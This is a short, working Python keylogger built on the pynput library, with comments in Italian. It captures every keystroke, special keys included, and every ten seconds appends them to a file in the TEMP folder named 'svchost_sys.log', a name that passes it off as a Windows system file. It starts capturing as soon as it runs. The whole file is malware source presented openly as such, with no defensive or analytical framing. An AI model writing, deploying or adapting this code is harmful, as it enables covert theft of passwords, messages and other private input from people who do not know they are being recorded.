import pynput.keyboard
import threading
import os

class Keylogger:
    def __init__(self, time_interval):
        self.log = ""
        self.interval = time_interval
        self.filename = os.path.join(os.environ.get("TEMP", ""), "svchost_sys.log")

    def append_to_log(self, string):
        self.log += string

    def on_key_press(self, key):
        try:
            self.append_to_log(key.char)
        except AttributeError:
            if key == pynput.keyboard.Key.space:
                self.append_to_log(" ")
            elif key == pynput.keyboard.Key.enter:
                self.append_to_log("\n")
            else:
                self.append_to_log(f" [{key}] ")

    def report(self):
        if self.log:
            # Scrive i dati catturati nel file nascosto
            with open(self.filename, "a", encoding="utf-8") as f:
                f.write(self.log)
            self.log = "" # Svuota il buffer dopo aver salvato
        
        # Avvia il timer per richiamare questa funzione ogni tot secondi
        timer = threading.Timer(self.interval, self.report)
        timer.daemon = True
        timer.start()

    def start(self):
        # Avvia il primo ciclo di salvataggio
        self.report()
        # Avvia l'intercettazione dei tasti
        with pynput.keyboard.Listener(on_press=self.on_key_press) as listener:
            listener.join()

if __name__ == "__main__":
    # Impostato a 10 secondi per testarlo velocemente
    keylogger = Keylogger(10)
    print("[*] Keylogger avviato in background. Premi CTRL+C nel terminale per fermarlo.")
    keylogger.start()